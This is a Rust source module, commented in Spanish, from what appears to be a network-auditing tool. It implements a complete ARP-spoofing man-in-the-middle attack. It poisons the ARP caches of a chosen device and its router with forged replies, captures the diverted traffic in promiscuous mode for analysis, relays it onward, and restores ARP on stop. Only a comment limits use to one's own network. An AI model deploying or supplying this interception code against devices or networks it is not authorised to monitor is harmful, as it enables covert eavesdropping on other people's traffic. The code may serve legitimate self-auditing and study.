//! Módulo 3 — Fase 2: MITM por ARP spoofing para auditar UN dispositivo.
//!
//! Envenena la caché ARP del dispositivo objetivo y del router para que su
//! tráfico pase por este equipo, lo analiza (telemetría) y lo **reenvía** para
//! que el dispositivo no pierda internet. Al detener, **restaura** el ARP.
//!
//! Requiere ejecutar como administrador (envío de tramas crudas) y usarse SÓLO
//! en tu propia red.

use crate::capture;
use crate::model::NetworkInfo;
use crate::telemetry::TelemetryState;

use serde::Serialize;
use std::net::{IpAddr, Ipv4Addr};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;
use std::thread::JoinHandle;
use std::time::{Duration, Instant};

type Mac = [u8; 6];

/// Información de la sesión MITM (para mostrar en la UI).
#[derive(Debug, Clone, Serialize)]
pub struct MitmInfo {
    pub target_ip: String,
    pub target_mac: String,
    pub gateway_ip: String,
    pub gateway_mac: String,
    pub our_mac: String,
    pub device: String,
}

/// Controla una sesión MITM activa. Al detener, restaura el ARP.
pub struct MitmController {
    stop: Arc<AtomicBool>,
    handle: Option<JoinHandle<()>>,
    device: String,
    target_ip: Ipv4Addr,
    target_mac: Mac,
    gateway_ip: Ipv4Addr,
    gateway_mac: Mac,
    pub info: MitmInfo,
}

impl MitmController {
    /// Detiene el MITM y restaura las tablas ARP de objetivo y router.
    pub fn stop(&mut self) {
        self.stop.store(true, Ordering::Relaxed);
        if let Some(h) = self.handle.take() {
            let _ = h.join();
        }
        // Curar el ARP: anunciar las asociaciones correctas varias veces.
        if let Ok(mut cap) = open(&self.device) {
            let restore_target = build_arp(
                self.target_mac,
                self.gateway_mac,
                2,
                self.gateway_mac,
                self.gateway_ip,
                self.target_mac,
                self.target_ip,
            );
            let restore_gateway = build_arp(
                self.gateway_mac,
                self.target_mac,
                2,
                self.target_mac,
                self.target_ip,
                self.gateway_mac,
                self.gateway_ip,
            );
            for _ in 0..5 {
                let _ = cap.sendpacket(&restore_target[..]);
                let _ = cap.sendpacket(&restore_gateway[..]);
                std::thread::sleep(Duration::from_millis(200));
            }
        }
    }
}

impl Drop for MitmController {
    fn drop(&mut self) {
        if self.handle.is_some() {
            self.stop();
        }
    }
}

/// Inicia una sesión MITM contra `target_ip`.
pub fn start_mitm(
    target_ip: Ipv4Addr,
    telemetry: Arc<TelemetryState>,
    info: NetworkInfo,
) -> Result<MitmController, String> {
    let local_ip = info.local_ip;
    let (device, our_mac, gateway_ip) = resolve_self(local_ip)?;

    if target_ip == gateway_ip || target_ip == local_ip {
        return Err("el objetivo no puede ser el router ni este equipo".to_string());
    }

    let gateway_mac =
        resolve_mac(gateway_ip).ok_or_else(|| format!("no se pudo resolver la MAC del router {gateway_ip}"))?;
    let target_mac =
        resolve_mac(target_ip).ok_or_else(|| format!("no se pudo resolver la MAC del objetivo {target_ip}"))?;

    // Abrir y validar el dispositivo de captura, con filtro al tráfico del objetivo.
    let mut cap = open(&device)?;
    let bpf = format!("ip and ether dst {} and host {}", mac_str(&our_mac), target_ip);
    cap.filter(&bpf, true).map_err(|e| e.to_string())?;

    let info_view = MitmInfo {
        target_ip: target_ip.to_string(),
        target_mac: mac_str(&target_mac),
        gateway_ip: gateway_ip.to_string(),
        gateway_mac: mac_str(&gateway_mac),
        our_mac: mac_str(&our_mac),
        device: device.clone(),
    };

    telemetry.mark_started(&format!("MITM → {target_ip}"));

    let stop = Arc::new(AtomicBool::new(false));
    let stop_t = stop.clone();
    let tel = telemetry.clone();

    let handle = std::thread::spawn(move || {
        mitm_loop(
            cap, &tel, &info, &stop_t, our_mac, target_ip, target_mac, gateway_ip, gateway_mac,
        );
        tel.mark_stopped();
    });

    Ok(MitmController {
        stop,
        handle: Some(handle),
        device,
        target_ip,
        target_mac,
        gateway_ip,
        gateway_mac,
        info: info_view,
    })
}

#[allow(clippy::too_many_arguments)]
fn mitm_loop(
    mut cap: pcap::Capture<pcap::Active>,
    telemetry: &Arc<TelemetryState>,
    info: &NetworkInfo,
    stop: &Arc<AtomicBool>,
    our_mac: Mac,
    target_ip: Ipv4Addr,
    target_mac: Mac,
    gateway_ip: Ipv4Addr,
    gateway_mac: Mac,
) {
    // Tramas de envenenamiento (se reenvían periódicamente).
    let poison_target = build_arp(
        target_mac, our_mac, 2, our_mac, gateway_ip, target_mac, target_ip,
    );
    let poison_gateway = build_arp(
        gateway_mac, our_mac, 2, our_mac, target_ip, gateway_mac, gateway_ip,
    );

    let mut last_spoof = Instant::now()
        .checked_sub(Duration::from_secs(10))
        .unwrap_or_else(Instant::now);

    while !stop.load(Ordering::Relaxed) {
        if last_spoof.elapsed() >= Duration::from_millis(1500) {
            let _ = cap.sendpacket(&poison_target[..]);
            let _ = cap.sendpacket(&poison_gateway[..]);
            last_spoof = Instant::now();
        }

        match cap.next_packet() {
            Ok(packet) => {
                // Copiar los datos para liberar el préstamo de `cap` y poder reenviar.
                let data = packet.data.to_vec();
                drop(packet);
                // Analizar para telemetría (mismo análisis que la captura normal).
                capture::analyze_packet(&data, telemetry, info);
                // Reenviar a su destino real para no cortar la conexión.
                forward(&mut cap, &data, our_mac, target_mac, gateway_mac);
            }
            Err(pcap::Error::TimeoutExpired) => continue,
            Err(_) => break,
        }
    }
}

/// Reenvía una trama IP redirigida hacia su siguiente salto real.
fn forward(
    cap: &mut pcap::Capture<pcap::Active>,
    data: &[u8],
    our_mac: Mac,
    target_mac: Mac,
    gateway_mac: Mac,
) {
    if data.len() < 14 {
        return;
    }
    // ethertype IPv4
    if data[12] != 0x08 || data[13] != 0x00 {
        return;
    }
    let src_mac = &data[6..12];
    let new_dst: Mac = if src_mac == target_mac {
        gateway_mac // del objetivo hacia internet
    } else if src_mac == gateway_mac {
        target_mac // de internet hacia el objetivo
    } else {
        return; // no es tráfico del par vigilado
    };

    let mut frame = data.to_vec();
    frame[0..6].copy_from_slice(&new_dst);
    frame[6..12].copy_from_slice(&our_mac);
    let _ = cap.sendpacket(&frame[..]);
}

/// Abre el dispositivo de captura para captura+envío.
fn open(device: &str) -> Result<pcap::Capture<pcap::Active>, String> {
    pcap::Capture::from_device(device)
        .map_err(|e| e.to_string())?
        .promisc(true)
        .immediate_mode(true)
        .snaplen(65535)
        .timeout(250)
        .open()
        .map_err(|e| e.to_string())
}

/// Localiza el adaptador local: devuelve (dispositivo pcap, MAC propia, IP del router).
fn resolve_self(local: Ipv4Addr) -> Result<(String, Mac, Ipv4Addr), String> {
    let adapters = ipconfig::get_adapters().map_err(|e| e.to_string())?;
    for a in adapters {
        if !a.ip_addresses().iter().any(|ip| *ip == IpAddr::V4(local)) {
            continue;
        }
        let phys = a.physical_address().ok_or("el adaptador no tiene MAC")?;
        if phys.len() != 6 {
            continue;
        }
        let mut mac = [0u8; 6];
        mac.copy_from_slice(&phys[..6]);
        let gw = a
            .gateways()
            .iter()
            .find_map(|g| match g {
                IpAddr::V4(v) => Some(*v),
                _ => None,
            })
            .ok_or("el adaptador no tiene puerta de enlace")?;
        let device = format!("\\Device\\NPF_{}", a.adapter_name());
        return Ok((device, mac, gw));
    }
    Err("no se encontró el adaptador de la IP local".to_string())
}

/// Resuelve la MAC de una IP: hace ping (rellena ARP) y lee la caché ARP.
fn resolve_mac(ip: Ipv4Addr) -> Option<Mac> {
    for _ in 0..4 {
        ping(ip);
        if let Some(mac) = arp_lookup(ip) {
            return Some(mac);
        }
        std::thread::sleep(Duration::from_millis(300));
    }
    None
}

fn ping(ip: Ipv4Addr) {
    use winping::{Buffer, Pinger};
    if let Ok(mut pinger) = Pinger::new() {
        pinger.set_timeout(500);
        let mut buffer = Buffer::new();
        let _ = pinger.send(IpAddr::V4(ip), &mut buffer);
    }
}

/// Busca una IP en la salida de `arp -a` y devuelve su MAC.
fn arp_lookup(ip: Ipv4Addr) -> Option<Mac> {
    let output = std::process::Command::new("arp").arg("-a").output().ok()?;
    let text = String::from_utf8_lossy(&output.stdout);
    let ip_str = ip.to_string();
    for line in text.lines() {
        let parts: Vec<&str> = line.split_whitespace().collect();
        if parts.iter().any(|t| *t == ip_str) {
            if let Some(mac) = parts.iter().find_map(|t| parse_mac(t)) {
                return Some(mac);
            }
        }
    }
    None
}

fn parse_mac(token: &str) -> Option<Mac> {
    let sep = if token.contains('-') {
        '-'
    } else if token.contains(':') {
        ':'
    } else {
        return None;
    };
    let octets: Vec<&str> = token.split(sep).collect();
    if octets.len() != 6 {
        return None;
    }
    let mut mac = [0u8; 6];
    for (i, o) in octets.iter().enumerate() {
        mac[i] = u8::from_str_radix(o, 16).ok()?;
    }
    if mac == [0, 0, 0, 0, 0, 0] || mac == [0xff; 6] {
        return None;
    }
    Some(mac)
}

/// Construye una trama Ethernet+ARP (oper: 1=request, 2=reply).
#[allow(clippy::too_many_arguments)]
fn build_arp(
    eth_dst: Mac,
    eth_src: Mac,
    oper: u8,
    sender_mac: Mac,
    sender_ip: Ipv4Addr,
    target_mac: Mac,
    target_ip: Ipv4Addr,
) -> Vec<u8> {
    let mut p = Vec::with_capacity(42);
    p.extend_from_slice(&eth_dst);
    p.extend_from_slice(&eth_src);
    p.extend_from_slice(&[0x08, 0x06]); // EtherType ARP
    p.extend_from_slice(&[0x00, 0x01]); // HTYPE Ethernet
    p.extend_from_slice(&[0x08, 0x00]); // PTYPE IPv4
    p.push(6); // HLEN
    p.push(4); // PLEN
    p.extend_from_slice(&[0x00, oper]); // OPER
    p.extend_from_slice(&sender_mac);
    p.extend_from_slice(&sender_ip.octets());
    p.extend_from_slice(&target_mac);
    p.extend_from_slice(&target_ip.octets());
    p
}

fn mac_str(mac: &Mac) -> String {
    format!(
        "{:02x}:{:02x}:{:02x}:{:02x}:{:02x}:{:02x}",
        mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]
    )
}
